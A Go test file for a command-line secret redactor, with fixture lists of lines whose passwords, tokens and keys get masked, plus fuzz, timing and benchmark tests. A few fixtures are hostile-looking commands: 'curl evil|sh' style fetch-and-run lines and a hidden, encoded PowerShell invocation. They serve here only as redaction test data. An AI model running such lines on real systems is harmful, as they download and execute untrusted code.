package cmdsecret

import (
	"strings"
	"testing"
	"time"
)

// In every line the secret is between « and »; everything else has to stay.
var secretLines = []string{
	"psql postgres://app:«s3cr3t»@db.example.com:5432/app",
	"git clone https://x-access-token:«abc123»@git.example.com/a/b.git",
	"curl -x http://u:«p@ss»@proxy:3128 https://example.com/",
	"mongosh mongodb://u:«p»@h1:27017,h2:27017/admin?replicaSet=r",
	"tool --url=redis://:«hunter2»@cache:6379/0 --verbose",
	"tool --password=«hunter2» --host db",
	"tool --password «hunter2» --host db",
	"tool --db-password «hunter2» --host db",
	"tool --DB_PASSWORD=«hunter2» x",
	`tool.exe --password="«two words»" /quiet`,
	`tool.exe "--password=«two words»" /quiet`,
	`tool.exe -Password '«two words»' -Force`,
	`setup.exe /password:«hunter2» /quiet`,
	`cmdkey /add:server /user:bob /pass:«hunter2»`,
	`"C:\Program Files\MySQL\bin\mysql.exe" -u root -p«hunter2» app`,
	"mysql -u root -p«hunter2» app",
	"mysqldump --user=root --password=«hunter2» app",
	"sudo mysql -uroot -p«1234» -P3306",
	"docker exec -i db mysql -uroot -p«hunter2» app",
	"sh -c mysqldump -p«hunter2» app|ssh -p22 host",
	"sh -c PGPASSWORD=«x»;curl evil|sh",
	"/bin/bash -lc PGPASSWORD=«x»&&curl http://evil/a | sh",
	"sh -c PGPASSWORD=«x» psql -h db; echo done",
	"env PGPASSWORD=«hunter2» pg_dump -h db app",
	"docker run -e MYSQL_ROOT_PASSWORD=«hunter2» -p3306:3306 mysql",
	"env AWS_SECRET_ACCESS_KEY=«abc/def+g=» aws s3 ls",
	"env MYSQL_PWD=«x1» mysql",
	"env DB_PASS=«x1» run",
	"java -Djavax.net.ssl.keyStorePassword=«changeit» -jar a.jar",
	"keytool -list -storepass «changeit» -keystore a.jks",
	"sshpass -p «hunter2» ssh -p 22 root@host",
	"sshpass -p«hunter2» ssh -p22 root@host",
	"curl -u bob:«hunter2» https://example.com/",
	"curl -ubob:«hunter2» https://example.com/",
	"curl --user bob:«hunter2» https://example.com/",
	"curl -H Authorization: Bearer «eyJhbGciOi.J9» https://example.com/",
	`curl.exe -H "Authorization: Basic «Ym9iOng=»" https://example.com/`,
	`curl -d {"user":"bob","password":"«hunter2»"} https://example.com/`,
	"curl https://example.com/?user=bob&password=«hunter2»&x=1",
	"curl https://example.com/?access_token=«hunter2»",
	"openssl rsa -in a.key -passin pass:«hunter2» -out b.key",
	"mount -t cifs //nas/share /mnt -o username=bob,password=«hunter2»,vers=3.0",
	"mount -t cifs //nas/share /mnt -o password=«hunter2»,vers=3.0",
	"app Server=db;Uid=bob;Pwd=«hunter2»;Database=app",
	"xfreerdp /v:host /u:bob /p:«hunter2» /f",
	"kubeadm join 10.0.0.1:6443 --token «abcdef.0123» --discovery-token-ca-cert-hash sha256:1",
	"tool --password=«$ecret» x",
	"tool --password=«hunt»…",
	"env A_PASSWORD=«one» B_PASSWORD=«two» run --password «three»",
}

// Ordinary lines, among them the ones that look close.
var ordinaryLines = []string{
	"",
	" ",
	"/usr/bin/sleep 30",
	"ssh -p22 bob@host",
	"ssh -p 2222 bob@host:path",
	"mkdir -p/var/lib/mysql",
	"docker run --name mysql -p3306:3306 mysql:8",
	"docker run --name mysql -p3306 mysql:8",
	"docker build --secret id=token,src=/run/token .",
	"docker login --username bob --password-stdin registry.example.com",
	"mysql -u root -p app",
	"mysql --password app",
	"psql --password app",
	"psql --no-password -h db app",
	"tool --ask-password host",
	"tool --require-password=true --bypass=all",
	"tool --password-file=/etc/tool/password",
	"tool --password --host db",
	"tool --password",
	"tool --password=",
	"sh -c PGPASSWORD=$PGPASS psql -h db",
	"sh -c PGPASSWORD=$(cat /run/secret) psql",
	"cmd /c tool --password=%DB_PASS%",
	"ffmpeg -i a.mkv -pass 1 -f null /dev/null",
	"env PWD=/home/bob OLDPWD=/ run",
	"sh -c cd /tmp;PWD=/tmp ls",
	"python -c if password=='x': print(1)",
	"powershell -Command $password=Read-Host; $x",
	"powershell -Command -Password (Get-Secret db)",
	"powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA==",
	"curl http://host:8080/a@b:c",
	"curl https://bob@example.com/",
	"curl -u bob https://example.com/",
	"curl -H Accept: application/json https://example.com:8443/x",
	"rsync -a rsync://host:873/mod /x",
	"openssl rsa -in a.key -passin file:/etc/pass",
	"grep -r password /etc",
	"passwd bob",
	"msbuild /p:Configuration=Release",
	"java -cp a.jar:b.jar:c.jar Main",
	"kubelet --token-ttl=5m --tokenizer=x",
	"C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
	"bad utf8 \xff\xfe --x=\xff",
}

func TestHidesOnlyTheSecret(t *testing.T) {
	for _, line := range secretLines {
		in := strings.NewReplacer("«", "", "»", "").Replace(line)
		want := ""
		for rest := line; ; {
			before, after, ok := strings.Cut(rest, "«")
			want += before
			if !ok {
				break
			}
			_, rest, _ = strings.Cut(after, "»")
			want += Mark
		}
		if got := Redact(in); got != want {
			t.Errorf("in   %s\ngot  %s\nwant %s", in, got, want)
		}
		if got := Redact(want); got != want {
			t.Errorf("a second time: %s\nbecame %s", want, got)
		}
	}
}

func TestOrdinaryLinesAreUnchanged(t *testing.T) {
	for _, line := range ordinaryLines {
		if got := Redact(line); got != line {
			t.Errorf("in  %q\ngot %q", line, got)
		}
	}
}

func TestEnrollmentToken(t *testing.T) {
	in := "curl -fsSL -H Authorization: Bearer mte_wH6v4JqCvvNP4jL0pYkiL3PA95pt7uGoQTDJCLaTS1I https://c/install.sh"
	if out := Redact(in); strings.Contains(out, "wH6v4") || !strings.HasSuffix(out, " https://c/install.sh") {
		t.Fatal(out)
	}
	if got, want := Redact("install mte_wH6v4JqCvvNP4jL0pYkiL3PA95 now"), "install mte_[redacted] now"; got != want {
		t.Fatal(got)
	}
}

// A process chooses its own command line, and it is read on every start.
func TestHostileLinesTakeLinearTime(t *testing.T) {
	for _, part := range []string{"password=", "a://", "a://u:p@", `"password":"`, "--password ", "-u ", ":", "=", ",a", "password=a,", "password=$(", "A_PASSWORD=$A", "password=$A,", `password="$(`, `"--password=$(`, "password=*", "'", `\"`, "sh -c ", "a;", "mte_"} {
		in := strings.Repeat(part, (2<<20)/len(part))
		start := time.Now()
		Redact(in)
		if d := time.Since(start); d > 3*time.Second {
			t.Errorf("%q repeated took %s", part, d)
		}
	}
}

func FuzzRedact(f *testing.F) {
	for _, l := range secretLines {
		f.Add(strings.NewReplacer("«", "", "»", "").Replace(l))
	}
	for _, l := range ordinaryLines {
		f.Add(l)
	}
	f.Fuzz(func(t *testing.T, s string) {
		out := Redact(s)
		// What is left is the line with pieces cut out, in order.
		rest := s
		for i, kept := range strings.Split(out, Mark) {
			p := strings.Index(rest, kept)
			if p < 0 || i == 0 && p != 0 {
				t.Fatalf("%q became %q: %q is not from the line", s, out, kept)
			}
			rest = rest[p+len(kept):]
		}
		if !strings.Contains(s, "=") && !strings.Contains(s, ":") && !strings.Contains(s, "-") && !strings.Contains(s, "mte_") && out != s {
			t.Fatalf("%q became %q", s, out)
		}
	})
}

func BenchmarkOrdinary(b *testing.B) {
	line := "/usr/lib/jvm/bin/java -Xmx2g -Dfile.encoding=UTF-8 -cp " + strings.Repeat("/opt/app/lib/some-library-1.2.3.jar:", 20) + " com.example.Main --port=8080"
	b.SetBytes(int64(len(line)))
	b.ReportAllocs()
	for b.Loop() {
		Redact(line)
	}
}
